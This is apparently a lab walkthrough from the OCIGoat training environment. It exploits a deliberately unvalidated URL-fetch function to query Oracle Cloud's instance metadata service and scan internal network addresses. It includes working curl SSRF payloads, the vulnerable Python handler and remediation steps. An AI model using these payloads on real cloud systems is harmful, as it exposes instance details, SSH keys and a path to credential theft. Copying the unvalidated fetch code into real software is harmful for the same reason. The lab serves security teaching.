# Server-Side Request Forgery (SSRF) Part 1 — Instance Metadata

## Objective

Exploit the SSRF vulnerability in the blog post image URL field to access the **OCI Instance Metadata Service** at `http://169.254.169.254/opc/v1/instance/` and retrieve compute instance details.

## Prerequisites

- Access to the OCIGoat Module 1 API Gateway URL
- `curl` or a REST client

## Steps

### 1. Understand the SSRF Surface

The `handle_save_post` function accepts an `image` URL but does not validate it. The `handle_ssrf` endpoint explicitly fetches any URL provided:

```bash
# Test with a benign URL first
curl -X POST "${API_GATEWAY_URL}/ssrf" \
  -H "Content-Type: application/json" \
  -d '{"url": "http://example.com"}'
```

**Expected Response:**

```json
{
  "url": "http://example.com",
  "status_code": 200,
  "headers": { ... },
  "body": "<!doctype html>..."
}
```

### 2. Access OCI Instance Metadata

The OCI Instance Metadata Service is available at `http://169.254.169.254`. Use the SSRF to query it:

```bash
curl -X POST "${API_GATEWAY_URL}/ssrf" \
  -H "Content-Type: application/json" \
  -d '{"url": "http://169.254.169.254/opc/v1/instance/"}'
```

**Expected Response:**

```json
{
  "url": "http://169.254.169.254/opc/v1/instance/",
  "status_code": 200,
  "headers": { ... },
  "body": "{
    \"availabilityDomain\": \"Uocm:PHX-AD-1\",
    \"compartmentId\": \"REPLACE_WITH_YOUR_COMPARTMENT_OCID\",
    \"displayName\": \"ocigoat-dev-instance\",
    \"hostname\": \"ocigoat-dev-instance\",
    \"id\": \"REPLACE_WITH_YOUR_INSTANCE_OCID\",
    \"image\": \"REPLACE_WITH_YOUR_IMAGE_OCID\",
    \"metadata\": { \"ssh_authorized_keys\": \"ssh-rsa AAAA...\" },
    \"region\": \"phx\",
    \"shape\": \"VM.Standard.E3.Flex\",
    \"state\": \"RUNNING\",
    \"timeCreated\": \"2026-01-15T10:30:00.000Z\"
  }"
}
```

### 3. Extract Key Information from Metadata

From the metadata response, extract these critical values:

| Field | Value | Use |
|---|---|---|
| `compartmentId` | `REPLACE_WITH_YOUR_COMPARTMENT_OCID` | Target for IAM operations |
| `id` | `REPLACE_WITH_YOUR_INSTANCE_OCID` | Instance OCID for dynamic group matching |
| `region` | `phx` | Region for API calls |
| `shape` | `VM.Standard.E3.Flex` | Instance type |
| `displayName` | `ocigoat-dev-instance` | Instance name |

### 4. SSRF via Blog Post Image URL

The same SSRF can be triggered through the `/save-post` endpoint by setting the `image` field:

```bash
curl -X POST "${API_GATEWAY_URL}/save-post" \
  -H "Content-Type: application/json" \
  -d '{
    "title": "SSRF Test",
    "author": "attacker",
    "content": "testing",
    "image": "http://169.254.169.254/opc/v1/instance/"
  }'
```

The function stores the URL. If the frontend or a background process fetches the image, it triggers SSRF.

### 5. Enumerate Internal Network

Use SSRF to scan internal services:

```bash
# Check other OCI metadata paths
curl -X POST "${API_GATEWAY_URL}/ssrf" \
  -H "Content-Type: application/json" \
  -d '{"url": "http://169.254.169.254/opc/v1/instance/"}'

# Try to reach internal VCN resources
curl -X POST "${API_GATEWAY_URL}/ssrf" \
  -H "Content-Type: application/json" \
  -d '{"url": "http://10.0.0.5:8080/"}'
```

## Expected Output

- Full OCI instance metadata JSON including compartment OCID, instance OCID, region, shape, and SSH authorized keys
- Compartment ID to be used in subsequent IAM escalation steps
- Instance ID confirming it matches the over-privileged dynamic group

## Explanation

### Why It Works

The `handle_ssrf` function fetches any URL the user provides with no restrictions:

```python
def handle_ssrf(data):
    url = data.get("url", "")
    if not url:
        return make_response({"error": "URL parameter required"}, 400)
    try:
        resp = http_requests.get(url, timeout=10)
        return make_response({
            "url": url,
            "status_code": resp.status_code,
            "headers": dict(resp.headers),
            "body": resp.text[:5000],
        }, 200)
```

No URL allowlisting, no blocklist for private IPs (169.254.x.x, 10.x.x.x, etc.), and no restriction on protocols.

### OCI Context

OCI Functions with VCN access (configured via subnet in the application) can reach the Instance Metadata Service at `http://169.254.169.254`. The OCI metadata endpoints are:

- `/opc/v1/instance/` — Instance details (compartment, shape, region, etc.)
- `/opc/v1/identity/` — Instance principal tokens (covered in Part 2)
- `/opc/v2/instance/` — IPv6-enabled metadata

The function application is configured with a subnet in `main.tf`:

```hcl
resource "oci_functions_application" "blog_application" {
  subnet_ids = [oci_core_subnet.OCIGOAT_public_subnet.id]
}
```

This VCN attachment allows the function to reach internal network resources.

### Attack Chain

```
Attacker sends POST /ssrf with url=http://169.254.169.254/opc/v1/instance/
        │
        ▼
OCI Function makes HTTP GET to 169.254.169.254
        │
        ▼
OCI Metadata Service returns instance details
        │
        ▼
Attacker gains: compartment OCID, instance ID, region, shape
        │
        ▼
Used in Part 2 to extract auth tokens
```

### Remediation

1. **Block private IP ranges:** Reject URLs pointing to `169.254.x.x`, `10.x.x.x`, `172.16-31.x.x`, `192.168.x.x`, and `localhost`.
2. **Use an allowlist:** Only permit URLs to trusted domains.
3. **Remove the SSRF endpoint:** The `/ssrf` endpoint serves no legitimate purpose.
4. **Restrict Function networking:** If the function doesn't need VCN access, remove the subnet configuration.
